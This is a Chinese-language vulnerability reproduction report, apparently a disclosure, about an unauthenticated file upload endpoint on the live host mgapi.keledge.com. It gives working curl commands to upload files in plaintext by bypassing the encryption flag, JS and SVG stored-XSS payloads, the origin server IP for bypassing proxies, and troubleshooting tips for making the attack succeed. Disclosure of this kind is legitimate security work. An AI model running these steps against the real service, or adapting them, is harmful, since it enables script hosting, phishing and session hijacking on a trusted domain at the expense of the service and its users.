# mgapi.keledge.com /DataFile/Upload 未授权任意文件上传 + 受信域存储型XSS

## 前置条件
- 无需任何账号 / 登录态 / token / Cookie，直连 https://mgapi.keledge.com（必要时 --resolve 源站 IP 并禁用本地代理）。

## 关键结论
1. 接口 `POST /DataFile/Upload` 无鉴权，任意人可上传任意文件，落盘于 `/files/upload/{md5前3}/{md5}.{ext}`（保留原始扩展名），经同路径静态可访问。
2. `sourceFileIsEncrypted` 是客户端可控表单字段（默认 `true` 加密落盘，置 `false` 即明文落盘），返回体 `SourceFileIsEncrypted=0` 表示已明文落盘 —— 绕过原报告的"落盘加密"缓解。
3. 静态文件服务对 `.js` 返回 `application/javascript`、`.svg` 返回 `image/svg+xml` 原样回显，可在 mgapi.keledge.com 受信域托管并执行任意脚本（存储型XSS / 钓鱼 / 会话劫持）。
4. 服务端 RCE 路径被堵死：扩展名黑名单（`aspx/php/jsp/asax/htm/html/ashx/asmx/ascx/asp/exe` 上传即 404）+ `.config/.cs` 读取 404 + `.cshtml` 以 `text/plain` 返回不执行 + 静态文件只读服务。

## 复现步骤

### Step 1 — 明文 JS 上传（绕过加密）
```bash
curl -sk 'https://mgapi.keledge.com/DataFile/Upload' \
  -F 'file=@payload.js;filename=poctest.js' \
  -F 'fileType=attachment' \
  -F 'sourceFileIsEncrypted=false' \
  -F 'isConvert=false'
```
返回（判据）：
```json
{"Success":true,"Code":200,"Description":"成功","Data":{
  "FileName":"poctest.js",
  "Url":"/files/upload/a0c/a0ca8a1ae502db0da6283fe62b543764.js",
  "SourceFileIsEncrypted":0,
  "DownloadUrl":"https://mgapi.keledge.com/files/upload/a0c/a0ca8a1ae502db0da6283fe62b543764.js"}}
```

payload.js 内容：
```javascript
// KELEDGE_STORED_XSS_POC
document.title = "XSS_POC_"+document.domain;
alert("XSS on "+document.domain);
```

### Step 2 — 可执行 JS 原样回显
```bash
curl -sk 'https://mgapi.keledge.com/files/upload/a0c/a0ca8a1ae502db0da6283fe62b543764.js'
```
判据：`HTTP 200`，`Content-Type: application/javascript`，body 原样回显 JS 源码。

### Step 3 — SVG 存储型XSS
上传 `filename=x.svg`，内容：
```svg
<svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS_SVG_'+document.domain)">
```
回读返回 `HTTP 200`，`Content-Type: image/svg+xml`，body 含 `onload` 脚本，浏览器直接打开即执行。

## 落盘路径规则
- `Token = md5(文件内容)`，`Url = /files/upload/{Token前3}/{Token}.{ext}`，basename 被 md5 替换，无法路径穿越。

## 扩展名矩阵（实测）
- 上传即 404（黑名单）：`aspx php jsp asax htm html ashx asmx ascx asp exe`
- 上传成功但读取 404：`cs config`
- 上传成功、可原样读取：`txt json js svg cshtml pdf mht`（`cshtml` 返回 `text/plain` 不执行）

## 失败常见原因
- 忘记置 `sourceFileIsEncrypted=false` → 落盘被加密，回读为密文。
- 上传黑名单扩展名 → 上传接口直接 404 / 拒绝。
- 走本地代理导致请求异常 → 直连源站 IP（220.181.178.12）并禁用本地代理。